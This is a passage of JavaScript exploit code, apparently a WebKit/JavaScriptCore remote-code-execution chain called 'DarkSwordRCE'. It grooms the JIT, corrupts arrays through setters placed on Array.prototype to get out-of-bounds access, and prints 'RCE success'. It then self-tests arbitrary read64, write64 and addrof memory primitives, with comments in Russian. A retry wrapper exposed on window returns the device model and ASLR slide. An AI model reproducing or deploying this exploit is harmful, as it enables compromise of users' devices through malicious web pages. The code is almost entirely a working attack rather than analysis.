            x.push(1.1,z,2,3,4,5,6,7,8,9,1,2,3,4,5,6,1.1,z,2,3,4,5,6,7,8,9,1,2,3,4,5,6,1.1,z,2,3,4,5,6,7,8,9,1,2,3,4,5,6,1.1,z,2,3,4,5,6,7,8,9,1,2,3,4,5,6,1.1,z,2,3,4,5,6,7,8,9,1,2,3,4,5,6);
        }

        otherGlobalObject.dontjitme_contigious = () => {
            for (let i = 0; i < 10000; i++){
                let regexp = new otherGlobalObject.RegExp('a', 'g');
                let a = new otherGlobalObject.String('a');
                let magic = a.match(regexp);
                otherGlobalObject.dopush_contigious(magic);
            }
        }

        const dopush_float = (x) => {
            x.push(1.1,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0);
        }

        const dontjitme_float = () => {
            for (let i = 0; i < 10000; i++){
                let arr = new Array(1);
                arr[0] = 1.1;
                dopush_float(arr);
            }
        }

        let oob_object = new Array(1);
        oob_object[0] = 1.1;
        oob_object[1001] = 1.1;
        oob_object.length = 4;
        let testvar = undefined;
        otherGlobalObject.Object.defineProperty(otherGlobalObject.Array.prototype, 128662, {set(v) {for(let i = 0; i < holes_to_add; i++){ the_oob_object[0] = v;} return 42;}}); null;

        let counter = 0;
        otherGlobalObject.Object.defineProperty(otherGlobalObject.Array.prototype, 128661, {set() {counter++; if (counter == 1) { doDoubleMagic();} return 42;}}); null;

        const doDoubleMagic = () => {
            let doublemagic = new Array(1);
            doublemagic[0] = 1.1;
            dopush_float(doublemagic);
        }

        otherGlobalObject.domagic = () => { 
            let regexp = new otherGlobalObject.RegExp('a', 'g');
            let a = new otherGlobalObject.String('a');
            let newmagic = a.match(regexp);
            let magic_indexes = new otherGlobalObject.Array(498, 1003, 2008, 4018, 8038, 16078, 32158, 64318, 128636); 
            for (let i of magic_indexes) { 
                newmagic[i] = 1;
            }
            otherGlobalObject.dopush_contigious(newmagic);
            return newmagic;
        }

        otherGlobalObject.dontjitme_contigious();
        dontjitme_float();

        return sleep(wait_for_jit_compilation_ms).then(() => {

            let debug_1 = otherGlobalObject.domagic(); null;

            the_oob_object.splice(30,0,1,2,3,4,5,6,7);

            //now we should have a victim with a nice length.

            var oob_array_idx = undefined;
            var overlap_array_idx = undefined;
            var overlap_idx_in_oob_array = undefined;
            var oob_array = undefined;


            const check_victim = () => {
                for (let j = 0; j < victim_cursor; j++){
                    if (victim_list[j].length > (victim_array_allocation_size*10)){
                        oob_array_idx = j;
                        break;
                    }
                }
                if(oob_array_idx === undefined){
                    return false;
                }
                oob_array = victim_list[oob_array_idx];
                for (let i = 1; i < victim_array_allocation_size*10; i++){
                    if(oob_array[i+1] === egg1 && oob_array[i+2] === egg2){
                        overlap_array_idx = oob_array[i+3];
                        overlap_idx_in_oob_array = i-1;
                        break;
                    }
                }
                if(overlap_array_idx === undefined){
                    return false;
                }
                this.oob_array = oob_array;
                this.overlap_idx_in_oob_array = overlap_idx_in_oob_array + 1;
                this.overlap_array = victim_list[overlap_array_idx];
                return true;
            }

            let got_victim = check_victim();
            if(!got_victim)
            {
                print("Failed RCE");
                return false;
            }
            print("RCE success");
            return this.stage1();
        });
    }  
}

// ==================== Самопроверки поверх настоящих примитивов ====================
// Вызывать ПОСЛЕ успешного start(). Если проверка провалена (pass === false) —
// примитивы не настоящие, и цепочка обязана упасть. pass === null = пропущено.
DarkSwordRCE.prototype.verifyPrims = function () {
    const checks = [];
    const p = this;

    // 1. read64: MH_MAGIC_64 (0xfeedfacf) на странице jsc_base
    if (p.jsc_base) {
        try {
            const magic = p.read64(p.jsc_base);
            const ok = (magic & 0xffffffffn) === 0xfeedfacfn || (magic >> 32n) === 0xfeedfacfn;
            checks.push({ name: 'read64: MH_MAGIC_64 на jsc_base', value: '0x' + magic.toString(16), pass: ok });
        } catch (e) {
            checks.push({ name: 'read64: MH_MAGIC_64 на jsc_base', value: String(e), pass: false });
        }
    } else {
        checks.push({ name: 'read64: MH_MAGIC_64 на jsc_base', value: 'detection не выполнен (билд вне таблицы офсетов)', pass: null });
    }

    // 2. read64: валидный указатель из globalThis (путь как в оригинале: globalThis+0x10 -> +0x38)
    try {
        const vm = p.read64(p.read64(p.addrof(globalThis).add(0x10n)).add(0x38n));
        checks.push({ name: 'read64: указатель VM из globalThis', value: '0x' + vm.toString(16), pass: vm !== 0n });
    } catch (e) {
        checks.push({ name: 'read64: указатель VM из globalThis', value: String(e), pass: false });
    }

    // 3. addrof: детерминизм + различимость разных объектов
    try {
        const a = {x: 1}, b = {x: 2};
        const aa = p.addrof(a), aa2 = p.addrof(a), bb = p.addrof(b);
        checks.push({ name: 'addrof: детерминизм + различимость', value: '0x' + aa.toString(16) + ' / 0x' + bb.toString(16), pass: aa === aa2 && aa !== bb });
    } catch (e) {
        checks.push({ name: 'addrof: детерминизм + различимость', value: String(e), pass: false });
    }

    // 4. write64: запись -> чтение обратно (jitAllowList_once, как в оригинале)
    if (p.offsets && p.offsets.JavaScriptCore__jitAllowList_once) {
        try {
            p.write64(p.offsets.JavaScriptCore__jitAllowList_once, 0xffffffffffffffffn);
            const after = p.read64(p.offsets.JavaScriptCore__jitAllowList_once);
            checks.push({ name: 'write64: запись->чтение jitAllowList_once', value: '0x' + after.toString(16), pass: after === 0xffffffffffffffffn });
        } catch (e) {
            checks.push({ name: 'write64: запись->чтение jitAllowList_once', value: String(e), pass: false });
        }
    } else {
        checks.push({ name: 'write64: запись->чтение jitAllowList_once', value: 'detection не выполнен', pass: null });
    }

    return checks;
};

// Обёртка для UI: start() с ретраями (в оригинальном rce_loader.js — 2 попытки)
window.runDarkSwordRCE = async function (maxAttempts) {
    maxAttempts = maxAttempts || 2;
    for (let attempt = 1; attempt <= maxAttempts; attempt++) {
        print('=== попытка ' + attempt + '/' + maxAttempts + ' ===');
        ourLog = [];
        try {
            const att = new DarkSwordRCE();
            const ok = await att.start();
            if (ok) {
                const checks = att.verifyPrims();
                return {
                    ok: true,
                    attempt: attempt,
                    checks: checks,
                    jsc_base: att.jsc_base || null,
                    device_model: att.device_model || null,
                    slide: att.slide || null,
                    log: ourLog.slice()
                };
            }
            print('попытка ' + attempt + ' не нашла жертву (Failed RCE)');
        } catch (e) {
            print('исключение: ' + (e && e.message ? e.message : e));
        }
    }
    return { ok: false, checks: [], log: ourLog.slice() };
};
